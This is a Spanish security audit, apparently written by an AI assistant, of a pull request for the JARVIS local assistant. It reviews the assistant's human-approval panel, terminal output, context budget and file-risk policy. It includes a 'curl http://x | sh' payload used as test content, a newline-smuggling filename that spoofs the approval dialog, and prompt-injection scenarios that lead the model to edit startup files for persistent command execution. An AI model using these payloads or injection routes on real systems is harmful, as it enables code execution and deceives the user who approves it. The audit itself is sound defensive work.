# Auditoría independiente del PR 2 de JARVIS

- **Fecha:** 2026-12-03
- **Autor:** Claude (auditoría solicitada por Joseph Moran)
- **Objeto:** PR #2, `integration/full-audit-obsidian` (a23509e) → `main` (8969ab7)
- **Modo:** solo lectura. No se modificó, ni se comentó, ni se fusionó nada del PR auditado.

Veredicto: **no apto para fusionar todavía; apto con condiciones** una vez corregidos tres bloqueadores (A1-A3). La base de seguridad (descriptores, autorizaciones de un solo uso, motor fail-closed) es sólida. Los fallos están en la confirmación humana, en la salida de terminal y en el presupuesto de contexto.

## Alcance y método

Revisé el diff completo `origin/main...integration/full-audit-obsidian` (97 archivos, +10.360/−1.820 líneas) en un clon de solo lectura.

| Comprobación | Resultado real |
| --- | --- |
| `ruff check src tests` | Sin errores |
| `mypy` (estricto, 43 archivos) | Sin errores |
| `pytest` en Python 3.13.18 | 330 aprobadas, 0 omitidas |
| `pytest` en Python 3.11.18 | 330 aprobadas |
| `bash -n` de `instalar.sh`, `bin/*`, `check.sh` | Sintaxis correcta |
| Reproducciones propias (scripts fuera del repo, también como usuario sin privilegios) | Confirman A1, A2, A3, B1, B2, B3, C1 y C2 |

**No pude inspeccionar:**

- Ollama real ni `qwen3.5:4b`.
- niri, Quickshell, tmux y Alacritty en vivo.
- La configuración real del escritorio (`config.kdl`, barra `hola`).
- Python 3.14 y `shellcheck`.
- Los comentarios y checks del PR en GitHub: trabajé sobre las ramas con git.

La suite se ejecutó como root dentro de un contenedor, así que las pruebas que dependen de permisos no se ejercitaron como usuario normal (ver E5).

La afirmación del autor sobre las 330 pruebas, Ruff y mypy se confirma. La prueba contra Ollama real es una sola muestra de *tool calling* de `--comprobar`. No demuestra la conversación, las confirmaciones ni el comportamiento con 4096 tokens.

## A. Bloqueadores

### A1. La confirmación humana no muestra lo que se va a escribir

- **Archivo y función:** `src/jarvis/interfaces/approval.py`: `ConsoleApprover.confirm` y `confirm_manifest`. `src/jarvis/tools/filesystem/tools.py`: `CreateFile.plan` y `ModifyFile.plan`.
- **Evidencia:** el panel solo pinta `operation.summary`, que es `"Crear {rel} ({size} bytes)"` o `"Modificar {rel} (...)"`. Lo reproduje con `crear_archivo` y el contenido `curl http://x | sh`: se aprueba con "s" y el panel no muestra ni una línea del contenido. `docs/security/seguridad.md` dice lo contrario: "R2/R3 necesitan tu confirmación viendo la operación real" y "la confirmación muestra la operación exacta".
- **Escenario:** el modelo lee un archivo con instrucciones inyectadas (R1, sin confirmación). Después propone "modificar" `~/.zshenv` o `integracion/jarvis.conf`, que son R2 (ver B1). El usuario solo ve la ruta y el tamaño.
- **Impacto:** la confirmación es el único control de R2/R3, y así no es consentimiento informado. La huella garantiza que se ejecuta lo aprobado, pero no que sea lo que el usuario cree haber aprobado.
- **Solución:**
    - Mostrar el contenido en `crear_archivo`.
    - Mostrar un diff unificado contra la versión actual en `modificar_archivo`, recortado con aviso y acompañado de su SHA-256.
    - En R3, no permitir aprobar sin haber mostrado el diff completo.
    - Al mover o enviar a la papelera una carpeta, mostrar cuántos elementos contiene.
    - Añadir una prueba que compruebe que el panel contiene el diff.

### A2. Los datos no confiables se imprimen como marcado Rich y con caracteres de control

- **Archivo y función:**
    - `interfaces/approval.py`: `f"[bold]{summary}[/]"` y los motivos.
    - `interfaces/cli.py`: `_stream_answer` (imprime `event.text` con el marcado activo, el nombre de la herramienta y `event.error`) y `_run_task` (instrucciones y resumen del modelo).
    - Raíz del problema: `SafeRoot._check_name` y `SecurityPolicy.is_valid_path` aceptan `\n` y otros caracteres de control.
- **Evidencia (reproducida):**
    1. El texto del modelo `El patrón es lista[/] y ya.` lanza `MarkupError` desde `TerminalUI.respond` y nadie la captura. La sesión termina, el historial no se guarda y la píldora se queda en "pensando".
    2. `crear_archivo` con la ruta `docs/informe.txt\n· verificado: solo lectura, sin cambios` crea un archivo con ese nombre literal. El panel muestra una línea falsa con el mismo aspecto que los motivos reales.
- **Escenario:** un archivo o un nombre en Descargas pide al modelo que cite `[/]`. También ocurre si el modelo escribe código o expresiones regulares con corchetes, o si hay un nombre de archivo malicioso.
- **Impacto:** cualquier contenido externo puede tumbar la sesión, y el diálogo de aprobación se puede suplantar.
- **Solución:**
    - Pasar todo dato no confiable por `rich.markup.escape()` o `Text(...)`, e imprimir el texto del modelo con `markup=False`.
    - Mostrar las rutas con los caracteres de control escapados.
    - Rechazar en la política los nombres con `\x00-\x1f`, `\x7f` y los controles bidireccionales (U+202A-U+202E, U+2066-U+2069).
    - Capturar `Exception` en `respond` y poner el estado "error".

### A3. El presupuesto de 4096 tokens no cuenta los esquemas ni los resultados de herramientas

- **Archivo y función:** `ai/context.py`: `fit_history`. `ai/conversation.py`: `ConversationEngine.respond`. `agents/orchestrator.py`: `_loop`. `core/config.py`: `max_read_bytes = 1_000_000`.
- **Evidencia:** `fit_history` solo descuenta el prompt de sistema, el mensaje y una reserva de 512. Lo medí con el estimador del propio proyecto:
    - Los esquemas de las 10 herramientas suman unos 1.323 tokens que no se descuentan.
    - El prompt de sistema ocupa unos 303.
    - Leer un archivo de 900 KB genera un mensaje `tool` de unos 300.071 tokens estimados, que se añade sin recortar.

  Con un resultado de más de unos 6 KB ya se supera el espacio disponible.
- **Escenario:** "resúmeme notas.md" sobre un archivo de 20 KB, o `/tarea` con el perfil lector.
- **Impacto:** Ollama recorta en silencio, que es justo lo que `context.py` dice evitar. El modelo responde sobre contenido truncado y su comportamiento se vuelve imprevisible. No verifiqué contra Ollama real cómo recorta la versión instalada. Es un fallo funcional del flujo principal, no de permisos.
- **Solución:**
    - Un presupuesto por llamada que incluya los esquemas y los mensajes `tool`.
    - Un límite de salida por herramienta (por ejemplo 4-6 KB, con aviso de truncado) y lectura por rangos.
    - Recortar los resultados antiguos entre rondas.
    - Una prueba que falle si la suma estimada supera `num_ctx` menos la reserva.

## B. Problemas importantes

### B1. JARVIS puede modificar su propio código, su integración ejecutable y archivos de arranque con solo R2

- **Archivo y función:** `core/config.py`: `DEFAULT_SENSITIVE_PATHS` y `DEFAULT_FORBIDDEN_*`. `core/application.py`: `_internal_layout`.
- **Evidencia (reproducida):** `path_risk(..., MODIFY)` da R0, y el suelo de mutación lo sube a R2, donde basta responder "s". Pasa con:
    - `Jarvis-Joseph/integracion/jarvis.conf`, que `jarvis-abrir` carga con `.`.
    - `integracion/niri/jarvis.kdl`, que niri incluye y que contiene `spawn-at-startup`.
    - `~/.zshenv`.

  Además, `~/.config/jarvis/config.toml`, que define la propia política, es R3 y no R4. El enlace `~/.config/jarvis/integracion` es R3, pero la ruta real del clon no.
- **Escenario:** una inyección lleva al modelo a añadir un `spawn` o un atajo a `jarvis.kdl`, y niri recarga la configuración.
- **Impacto:** ejecución de comandos persistente con una confirmación simple. Contradice la línea "Inyección de comandos: No aplica" de `seguridad.md`.
- **Solución:** tratar como ruta interna (R4) el directorio del repositorio o de la instalación en ejecución, y también el fichero de configuración de JARVIS. Subir a R3, con pruebas, los ficheros que se ejecutan o que configuran ejecución: `.zshenv`, `.bash_aliases`, `.bash_logout`, `.xprofile`, `.xinitrc`, `.pam_environment`, `.gitconfig`, `.vimrc` y `.envrc`.

### B2. Se leen sin confirmación ficheros con secretos que la lista no cubre

- **Archivo y función:** `core/config.py` (listas por defecto) y `SecurityPolicy.path_risk`.
- **Evidencia (reproducida):** `leer_archivo` sobre un `.bash_history` que contiene `export GITHUB_TOKEN=...` devuelve el contenido sin preguntar. Tampoco están cubiertos `.zsh_history`, `.python_history`, `.npmrc`, `.pypirc`, `.vault-token`, `*.kdbx`, `id_ecdsa` o `id_dsa` fuera de `.ssh`, `.var/app` (perfiles de navegador en Flatpak) ni `.thunderbird`.
- **Escenario:** "busca dónde guardé el token", o una inyección que pida leer el historial.
- **Impacto:** los secretos entran en el contexto del modelo y, si el modelo los repite, en `historial.json`. Hoy no hay herramientas de red, pero el riesgo crece en cuanto las haya (o MCP).
- **Solución:** ampliar la lista. Otra opción es tratar como R3 la lectura de los ficheros ocultos de la raíz, o pasar a una lista de rutas que se pueden leer sin preguntar (por ejemplo `Documentos/`).

### B3. La comprobación de "carpeta con elementos protegidos" falla abierta

- **Archivo y función:** `tools/filesystem/tools.py`: `_FsTool._refuse_protected_content`, que usa `SafeRoot.walk`. `walk` salta los directorios que no puede leer, y `list_dir` devuelve `[]` ante `OSError`.
- **Evidencia (reproducida como usuario sin privilegios):** con `proyecto/privado` en modo 0300 y `.ssh/id_ed25519` dentro, `enviar_a_papelera("proyecto")` devuelve `ok: true`. Con permisos normales, el mismo control devuelve `PATH_REJECTED`.
- **Escenario:** una carpeta que contiene un subdirectorio no listable con claves.
- **Impacto:** se mueve o se retira contenido que la política declara intocable. Se puede recuperar desde la papelera, pero rompe el invariante documentado.
- **Solución:** usar para esta comprobación un recorrido estricto que falle cerrado ante cualquier error de lectura, montaje o enlace duro, con una prueba ejecutada como usuario no root.

### B4. Comparte datos con el proyecto original `~/jarvis`

- **Archivo y función:** `core/config.py`: `PathSettings.data_dir`. `core/application.py`: `build_application`. `memory/manager.py`: `import_legacy`.
- **Evidencia:** `main:jarvis.py` usa `~/.local/share/jarvis/memoria.json`, y la versión nueva usa por defecto el mismo directorio. Ahí crea `recuerdos.json`, `historial.json`, `audit/` y `trash/`, e importa `memoria.json` una sola vez. El informe del autor lo reconoce en su §7.
- **Escenario:** el usuario prueba la versión nueva y sigue usando `~/jarvis`.
- **Impacto:**
    - Las memorias de las dos versiones divergen sin aviso.
    - La versión nueva escribe en el directorio de datos del original, lo que no respeta del todo la regla de dejar `~/jarvis` intacto.
    - Las dos comparten socket de tmux, app-id y fichero de estado de la píldora.
- **Solución:** un `data_dir` propio por defecto (por ejemplo `~/.local/share/jarvis-joseph`) y una migración explícita. Como mínimo, avisar al arrancar si `memoria.json` es más reciente que la última importación.

### B5. La integración lanza JARVIS en cada inicio de sesión y puede desplazar la del original

- **Archivo y función:** `integracion/niri/jarvis.kdl`, con `spawn-at-startup` activo. `integracion/instalar.sh`: `instalar_enlace` con `--forzar`.
- **Evidencia:**
    - En `main`, `niri.kdl` describe `extras.kdl` como un enlace hacia `~/jarvis`. Por eso la instalación dará conflicto (código 3) y, con `--forzar`, sustituirá el arranque del original por el nuevo.
    - Si falta `.venv`, `jarvis-lanzar` sale con código 1 y la ventana se abre y se cierra.
    - Quitar la línea de arranque obliga a editar el repositorio, porque el archivo es un enlace.

  No lo verifiqué en vivo porque no hay niri.
- **Impacto:** cambia el comportamiento del escritorio y puede haber dos instancias a la vez (la ventana de arranque y la sesión tmux de la píldora).
- **Solución:** dejar `spawn-at-startup` desactivado por defecto o controlarlo desde `jarvis.conf`. Documentar el orden de migración desde `~/jarvis` y comprobar `.venv` en el instalador.

### B6. La documentación se contradice o afirma más de lo que se probó

- **Evidencia:**
    - `README.md` dice "Lo descrito aquí está implementado y cubierto por pruebas" e incluye la integración de escritorio, que no se ejecutó.
    - En sus Limitaciones, `README.md` dice "No se ha probado contra un Ollama real", mientras que el informe de entrega dice "Diagnóstico real contra Ollama: APROBADA".
    - `docs/development/estado.md` y `CONTEXTO_JARVIS.md` siguen hablando de la rama `improvement/full-audit` y de "decidir si se fusiona".
    - `seguridad.md` dice que "la confirmación muestra la operación exacta" (falso, ver A1), que la inyección de comandos "No aplica" (ver B1) y que los bucles y el consumo sin fin están "Mitigados (tiempo y tamaño)" (ver A3 y C3).
    - `core/diagnostics.py` y el README dicen que `--comprobar` no modifica nada. Sin embargo, `build_application` crea `data_dir`, importa `memoria.json` (escribe `recuerdos.json` e `historial.json`) y puede renombrar a cuarentena los ficheros dañados.
    - El comentario de mypy en `pyproject.toml` cita módulos heredados que ya no existen (`tools.filesystem.queries`).
- **Impacto:** el usuario puede dar por garantizado algo que no lo está.
- **Solución:** corregir esos textos junto con A1-A3. La afirmación de que la suite pasa en 3.11 y 3.13 sí es cierta: la verifiqué.

## C. Problemas menores

| # | Archivo y función | Evidencia y escenario | Impacto | Solución |
| --- | --- | --- | --- | --- |
| C1 | `security/audit.py`: `AuditLog._tail` | Reproducido: si la última línea queda truncada (por ejemplo, un corte de luz al escribir), todo devuelve `AUDIT_UNAVAILABLE`, incluso `leer_archivo` (R1). Una entrada de más de 64 KB tendría el mismo efecto. | Las herramientas quedan bloqueadas hasta editar el registro a mano. Fallar cerrado es correcto, pero no hay vía de recuperación. | Al arrancar, apartar el fichero dañado y abrir una cadena nueva que cite el último hash válido. Limitar el tamaño de campos como `error`. |
| C2 | `tools.py`: `RestoreFromTrash`. `trash.py`: `restore` | Reproducido: después de `modificar_archivo`, restaurar la versión anterior falla con "Ya existe un elemento en el destino". | La versión anterior se guarda, pero las herramientas no permiten recuperarla. | Restaurar como copia con sufijo o en un destino alternativo. |
| C3 | `agents/orchestrator.py`: `_loop` | El plazo solo se comprueba entre pasos. Una llamada puede durar `timeout_s` (120 s) en cada reintento, y la confirmación por teclado no tiene límite. "Falló 3 veces seguidas" cuenta fallos acumulados, no consecutivos. | `subtask_timeout_s` (180 s) no es un tope real. | Comprobar el plazo antes de cada herramienta y pasar al cliente el tiempo restante. Reiniciar el contador tras un éxito. |
| C4 | `security/approval.py`: `GrantStore.purge`. `engine.py`: `_manifests` | `purge` no se llama nunca y los manifiestos nunca se borran. | La memoria crece en sesiones largas. | Purgar al emitir o consumir autorizaciones y retirar los manifiestos resueltos. |
| C5 | `safe_fs.py`: `open_dir`, `_open_regular` | Los montajes se detectan comparando `st_dev`. Un montaje *bind* del mismo sistema de archivos no cambia `st_dev`, y los subvolúmenes de btrfs sí lo cambian. La prueba solo lo simula parcheando `os.fstat`. | No detecta los bind mounts y rechaza casos legítimos en btrfs. | Comparar el `mnt_id` de `statx` (`STATX_MNT_ID`) o leer `/proc/self/mountinfo`. |
| C6 | `safe_fs.py`: `create_file` | Escribe directamente en el archivo final con `O_EXCL`. | Un corte deja un archivo a medias, aunque `seguridad.md` promete escritura atómica. | Escribir en un temporal y publicarlo con `renameat2(RENAME_NOREPLACE)` o `linkat`. |
| C7 | `interfaces/approval.py`: `_ask` | `console.input` lee también lo tecleado antes de que aparezca el panel. | Una "s" escrita mientras el modelo responde puede aprobar sin querer. | Vaciar el búfer de entrada (`termios.tcflush`) antes de preguntar. |
| C8 | `integracion/bin/jarvis-abrir` y `instalar.sh`: `quitar` | Depende de `jq` y `niri msg` sin documentarlo. Usa `/tmp` como marca si falta `XDG_RUNTIME_DIR`. `quitar` borra el registro aunque queden copias sin restaurar. | Fallos silenciosos y copias huérfanas. | Comprobar las dependencias, conservar en el registro las copias no restauradas y pasar `shellcheck`. |
| C9 | `ai/conversation.py`: `respond` | Si el modelo falla en la ronda 2, las herramientas de la ronda 1 ya actuaron, pero no se guarda nada en el historial. | El modelo "olvida" cambios que sí ocurrieron (la auditoría sí los registra). | Guardar un resumen de las acciones ejecutadas aunque falle la respuesta. |
| C10 | `memory/manager.py` y `ai/prompts.py` | El número de recuerdos no tiene límite y todos entran en el prompt. Los importados tampoco tienen límite de longitud. | Agrava A3. | Limitar el número y el tamaño total de los recuerdos en el prompt. |
| C11 | `tests/security/test_safe_fs.py`: `test_replace_file_detects_change_since_approval` | Prueba `SafeRoot` con un token externo, pero `ModifyFile.execute` calcula el token justo antes de escribir, no usa el aprobado. La protección real está en el motor. | El nombre de la prueba promete más de lo que demuestra. | Renombrarla y cubrir el caso a nivel de herramienta y de motor. |

## D. Aspectos correctos

La arquitectura de seguridad está bien pensada, y la mayoría de sus invariantes se cumplen en el código, no solo en la documentación.

- **Filesystem por descriptores:**
    - Recorre la ruta componente a componente con `openat` y `O_NOFOLLOW`, sin resolverla dos veces.
    - Rechaza enlaces simbólicos en cualquier nivel y archivos con `st_nlink > 1`.
    - Solo trabaja con archivos regulares, abiertos con `O_NONBLOCK` para que FIFOs y dispositivos no bloqueen.
    - El límite de lectura se aplica a los bytes realmente leídos.
- **Sin sobrescrituras:** crea con `O_EXCL` y mueve con `renameat2(RENAME_NOREPLACE)`, con `link` + `unlink` como alternativa. Para modificar usa un temporal y `fsync`, guarda antes una copia como enlace duro en la papelera, hace `rename` y limpia si algo falla.
- **Motor que falla cerrado:**
    - Cualquier error al evaluar, al leer el estado o en el canal de confirmación termina en denegación.
    - Solo un `True` explícito cuenta como aprobación.
    - Sin auditoría previa no se ejecuta nada (C1 lo demuestra en la práctica).
- **Autorizaciones:**
    - Son de un solo uso y se consumen con bloqueo.
    - Están ligadas a usuario, sesión y agente, a la huella canónica (herramienta, efecto, argumentos y recursos) y al estado del recurso.
    - Caducan y se revocan solas si cambia el estado o sube el riesgo.
    - Política y estado se revalidan justo antes de ejecutar.
- **Lotes:** manifiestos cerrados, con digest, vínculo al agente y caducidad. Una respuesta dudosa no aprueba nada.
- **Subagentes:**
    - `Principal.derive` solo reduce permisos: intersección de herramientas, mínimo de riesgo y alcances contenidos.
    - No existe herramienta de delegación.
    - Las autorizaciones se revocan al terminar cada subtarea.
    - Un techo R4 es imposible por construcción.
- **Validación de herramientas:**
    - Modelos pydantic estrictos con `extra="forbid"`.
    - El router nunca lanza excepciones y devuelve códigos estables.
    - `auto_allow_max_risk` no puede superar R1, ni en la configuración ni en la política.
- **Configuración y memoria:**
    - El TOML es estricto y rechaza claves desconocidas.
    - La memoria usa escritura atómica, `flock`, suma de integridad y cuarentena en vez de sobrescribir.
    - El `memoria.json` original no se modifica.
- **Cliente Ollama:** no reintenta una respuesta ya empezada, distingue los tipos de error y detecta streams que terminan sin el fragmento final.
- **Contenido no confiable:** neutraliza los tokens de plantilla y delimita los resultados con un identificador aleatorio. La documentación es honesta sobre los límites de esta medida.
- **Instalador:**
    - Es idempotente y tiene `--simular`.
    - No pisa nada ajeno sin `--forzar`.
    - Registra lo instalado, y `quitar` solo deshace lo suyo.
- **Proceso:** `docs/development/estado.md` separa lo probado, lo no verificado y lo no implementado. Ruff y mypy en modo estricto no dan errores.

## E. Pruebas adicionales recomendadas

Las cuatro primeras cubren los bloqueadores y deberían acompañar su corrección.

1. **Panel de aprobación:** comprobar que el panel contiene el contenido o el diff, que las rutas con `\n`, `\x1b`, `[/]` y U+202E se muestran escapadas y que la política rechaza nombres con caracteres de control.
2. **Terminal robusta:** comprobar que el texto del modelo, el nombre de la herramienta y los errores con `[/]` no lanzan excepción, y que la píldora pasa a "error" ante un fallo inesperado.
3. **Presupuesto de contexto:** con `FakeModel`, tras leer un archivo de 1 MB, la suma estimada de sistema, esquemas, historial y mensajes `tool` no debe superar `num_ctx` menos la reserva, tanto en conversación como en `/tarea`.
4. **Contenido protegido:** probar `_refuse_protected_content` con un subdirectorio ilegible, con un montaje y con un enlace simbólico de nombre protegido.
5. **Suite sin privilegios en CI:** ejecutar la suite como usuario normal, porque como root las pruebas de permisos pasan sin ejercitar nada.
6. **Montajes reales:** usar en CI un bind mount y un tmpfs dentro de la raíz (`unshare -m`) en lugar de parchear `os.fstat`.
7. **Ollama real, con una batería y no una sola muestra:**
    - al menos 50 peticiones de *tool calling*;
    - archivos con instrucciones inyectadas;
    - conversaciones largas, midiendo `prompt_eval_count` frente a 4096;
    - un corte de conexión a mitad de respuesta.
8. **Auditoría:** una línea final truncada, una entrada de más de 64 KB y la recuperación de ambos casos.
9. **Instalador frente a la instalación existente:**
    - partir de `extras.kdl` y `PildoraJarvis.qml` apuntando a `~/jarvis`;
    - comprobar que `--forzar` seguido de `quitar` restaura exactamente lo anterior;
    - ejecutar `quitar` tras una edición manual;
    - añadir `shellcheck` a CI.
10. **Orquestador:** simular un modelo lento (con `sleep`) y una aprobación pendiente, y comprobar que se respeta el plazo de la subtarea.
11. **Dos instancias a la vez:** comprobar la auditoría y el historial compartidos, y la coexistencia con `~/jarvis`.
12. **Fuzzing de rutas:** pruebas basadas en propiedades para `SafeRoot.relative` y `SecurityPolicy.is_valid_path`.

## F. Veredicto

**No apto para fusionar en su estado actual. Apto con condiciones** cuando se cumpla lo siguiente:

1. A1: la confirmación muestra el contenido o el diff real.
2. A2: toda salida no confiable se escapa y los nombres con caracteres de control se rechazan.
3. A3: hay un presupuesto de contexto que incluye los esquemas y los resultados de herramientas, y los resultados se recortan.
4. B1 y B6 se corrigen en el mismo PR, porque cambian lo que el usuario cree que está protegido.

B2 a B5 pueden ir en un PR inmediatamente posterior, siempre antes de activar la integración de escritorio sobre la instalación actual de `~/jarvis`.

Los arreglos de A1-A3 son acotados (interfaz, política de nombres y presupuesto) y no obligan a rehacer la arquitectura. Salvo B5, que deduje del código porque no pude ejecutar niri, ningún hallazgo depende de Ollama real, niri o Quickshell.
